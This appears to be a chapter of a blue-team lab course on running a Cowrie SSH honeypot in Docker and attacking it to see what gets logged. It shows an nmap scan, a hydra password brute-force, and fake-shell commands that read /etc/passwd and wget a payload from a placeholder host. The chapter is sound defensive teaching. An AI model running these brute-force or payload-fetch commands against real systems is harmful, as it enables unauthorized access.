# 04 — Honeypot (blue team): catch the attack

**Goal:** flip to the defender's side. Run a **honeypot** — a decoy system that pretends to be
vulnerable — attack it, and watch it **record every login attempt and command**. This is how
real defenders collect threat intelligence.

---

## What a honeypot is

A honeypot exposes **fake** services (SSH, FTP, databases, a web app) that look real but
**execute nothing**. Any connection to it is suspicious by definition (nobody has a reason to
touch a decoy), so it's a high-signal, low-noise alarm — and a recorder of attacker behaviour.

This lab uses **[Cowrie](https://github.com/cowrie/cowrie)** (a medium-interaction SSH/Telnet
honeypot) plus a set of fake service lures, run in hardened Docker containers.

> A full honeypot stack (a fake e-commerce company with Cowrie + a dozen fake services + a
> local dashboard) makes a richer lab, but you can reproduce the essentials with stock Cowrie,
> below.

### Quick Cowrie in Docker

```bash
docker run -d --name cowrie -p 2222:2222 -p 2223:2223 cowrie/cowrie:latest
```

- `2222` = fake SSH, `2223` = fake Telnet.
- Cowrie logs to a JSON file inside the container at
  `/cowrie/cowrie-git/var/log/cowrie/cowrie.json`.

A full multi-service honeypot additionally fakes FTP (`vsftpd 2.3.4` — a famously backdoored
banner that scanners pounce on), Redis, Docker API, MySQL, etc. Hardening worth copying:
**read-only root filesystem, all Linux capabilities dropped, `no-new-privileges`, non-root
user, memory/CPU/PID limits, and no outbound internet** — so even if an attacker "breaks in",
the container can't be used to attack anyone else.

---

## Attacking your own honeypot

### 1. Fingerprint it

```bash
nmap -Pn -sT -sV -p21,22,2222,3306,6379 <HONEYPOT_IP>
```

You'll see bait banners like `vsftpd 2.3.4`, a fake `OpenSSH`, `Redis`, `MySQL`. All fake.

### 2. Brute-force the fake SSH with `hydra`

```bash
# build small lists
printf 'root\nadmin\nubuntu\nuser\n' > users.txt
printf '123456\npassword\nroot\nadmin\n12345\n' > passes.txt

hydra -L users.txt -P passes.txt -t 4 ssh://<HONEYPOT_IP>:2222
```

| Flag | Meaning |
|------|---------|
| `-L users.txt` | List of usernames to try. |
| `-P passes.txt` | List of passwords to try. |
| `-t 4` | 4 parallel attempts. |
| `ssh://...:2222` | Protocol + target + port. |

Cowrie is usually configured to **accept** many logins on purpose — it *wants* the attacker
inside so it can watch them.

### 3. Log in and behave like an attacker

```bash
ssh -p 2222 root@<HONEYPOT_IP>   # accept any offered password
# inside the fake shell:
whoami; id; uname -a; cat /etc/passwd
wget http://example.com/payload.sh     # "downloaded" but NEVER executed
```

Cowrie serves a **convincing fake Linux shell** and records everything. The `wget`/`curl`
calls are logged but never run (and the container has no internet anyway).

### 4. Read what the honeypot caught

```bash
# from inside the container's log volume:
cat .../cowrie.json | python3 -c '
import sys, json, collections
c = collections.Counter()
for line in sys.stdin:
    try: e = json.loads(line)
    except: continue
    ev = e.get("eventid","")
    c[ev]+=1
    if ev=="cowrie.login.success": print("[LOGIN]", e.get("username"),":",e.get("password"),"from",e.get("src_ip"))
    if ev=="cowrie.command.input": print("[CMD]  ", e.get("input"))
print(dict(c))
'
```

You'll see every credential tried, every command typed, and the attacker's **SSH client
fingerprint** — e.g. `SSH-2.0-libssh` reveals a `hydra`-style tool; a specific `OpenSSH`
version can identify the attacker's own box. That fingerprint is real **threat intel**.

> 🧠 **Lesson:** the honeypot turns an attack into a *recording*. Exposed to the real
> internet, it starts logging live bots (Mirai, credential-stuffers) within hours — an
> eye-opening way to see how noisy the internet really is.

---

## ⚠️ Honeypot safety — this one can bite back

A honeypot **intentionally exposes services**. If you expose it to the internet carelessly,
you risk:

- An attacker escaping a weakly-isolated container.
- Your honeypot being used as a **relay** to attack others (your IP takes the blame).

Rules:
- Only expose a honeypot built with strong isolation (read-only FS, dropped caps, **no egress**).
- Keep the **management dashboard bound to `127.0.0.1`**, never public.
- When finished, **shut it down** (see [06-teardown-and-safety.md](06-teardown-and-safety.md)).

➡️ Next: **[05-mitm-bettercap.md](05-mitm-bettercap.md)**
